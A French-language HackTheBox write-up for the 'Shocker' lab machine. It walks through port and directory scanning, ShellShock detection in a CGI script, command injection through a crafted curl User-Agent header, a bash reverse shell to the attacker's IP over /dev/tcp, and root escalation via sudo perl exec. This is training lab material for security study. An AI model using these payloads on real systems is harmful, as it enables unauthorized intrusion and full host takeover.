---
description: >-
  Shocker HackTheBox Easy Linux machine writeup covering ShellShock Attack (User-Agent) and abusing Sudoers Privilege (Perl), with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Shocker HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/Shocker" %}

{% hint style="warning" %}
**Skills:**

* ShellShock Attack (User-Agent)
* Abusing Sudoers Privilege (Perl)
{% endhint %}

## Reconnaissance

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/{1C430D9A-27F2-456F-9DBE-AC430ABF1E3D}.png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (918).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -n -Pn -sS -vvv --min-rate 5000 10.10.10.56 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{B6D4D233-0C4D-4B4F-96FF-75065F290B7A}.png" alt="" width="563"><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard (80,2222)

<figure><img src="../../../.gitbook/assets/{58613390-EFD2-490E-B144-64A5B595CD40}.png" alt="" width="563"><figcaption></figcaption></figure>

Scan de la version des ports avec Nmap:

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p80,2222 10.10.10.56 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (919).png" alt=""><figcaption></figcaption></figure>

### Port 80 - HTTP

<figure><img src="../../../.gitbook/assets/image (920).png" alt=""><figcaption></figcaption></figure>

#### Enumeration des répertoires

Nous utilisons **WFuzz** pour identifier les répertoires accessibles :

```bash
wfuzz -c -t 200 --hc=404 -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt http://10.10.10.56/FUZZ/ | grep -v "#"
```

<figure><img src="../../../.gitbook/assets/image (921).png" alt=""><figcaption></figcaption></figure>

Cela nous révèle le répertoire **cgi-bin**, souvent associé à des scripts exploitables.

## Vulnerability ShellShock

#### Recherche de fichiers exploitables

Nous filtrons pour des fichiers avec des extensions comme `.sh`, `.pl`, ou `.cgi` :

```bash
wfuzz -c -t 200 --hc=404,403 -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -z list,sh-pl-cgi http://10.10.10.56/cgi-bin/FUZZ.FUZ2Z
```

Le fichier **user.sh** est identifié. Ce script semble dynamique et peut être vulnérable.

<figure><img src="../../../.gitbook/assets/image (922).png" alt=""><figcaption></figcaption></figure>

#### Détection de la vulnérabilité

Nous utilisons le script Nmap suivant pour tester la vulnérabilité :

```bash
nmap --script http-shellshock --script-args uri=/cgi-bin/user.sh -p80 10.10.10.56
```

Le scan confirme que le fichier **user.sh** est vulnérable à ShellShock.

<figure><img src="../../../.gitbook/assets/image (924).png" alt=""><figcaption></figcaption></figure>

#### Exécution de commandes

Pour tester l'exécution de commandes, nous utilisons **curl** avec un User-Agent malveillant :

```bash
curl -s -X GET "http://10.10.10.56/cgi-bin/user.sh" -H "User-Agent: () { :; }; echo; /usr/bin/whoami"
```

Cela retourne le nom de l'utilisateur actif.

<figure><img src="../../../.gitbook/assets/image (925).png" alt=""><figcaption></figcaption></figure>

#### Reverse Shell

Pour obtenir un shell inversé :

1. Écoutez sur le port 443 :

```bash
nc -nlvp 443
```

2. Injectez le payload suivant :

{% code overflow="wrap" %}
```bash
-H "User-Agent: () { :; }; echo; /bin/bash -c '/bin/bash -i >& /dev/tcp/10.10.14.7/443 0>&1'"
```
{% endcode %}

```bash
curl -s -X GET "http://10.10.10.56/cgi-bin/user.sh" -H "User-Agent: () { :; }; echo; /bin/bash -c '/bin/bash -i >& /dev/tcp/10.10.14.7/443 0>&1'"
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (926).png" alt=""><figcaption></figcaption></figure></div>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (927).png" alt="" width="563"><figcaption></figcaption></figure>

## Privilege Escalation

### Sudoers - Perl

Lors de l'analyse des droits **Sudoers**, on remarque que l'utilisateur a la permission d'exécuter `perl` en tant que **root**. Cela peut être vérifié avec la commande suivante :

```bash
sudo -l 
```

<figure><img src="../../../.gitbook/assets/{C9C8788B-FA82-4310-8975-BB72BD892772}.png" alt=""><figcaption></figcaption></figure>

#### Exploitation

Pour exploiter cette configuration et obtenir un shell avec des privilèges root, il suffit d'injecter la commande suivante :

{% embed url="https://gtfobins.github.io/gtfobins/perl/#sudo" %}

```bash
sudo /usr/bin/perl -e 'exec "/bin/sh";'
```

<figure><img src="../../../.gitbook/assets/image (928).png" alt="" width="563"><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (929).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{432DFD2D-D92E-4AE4-9971-EF602F58FA92}.png" alt="" width="521"><figcaption></figcaption></figure>
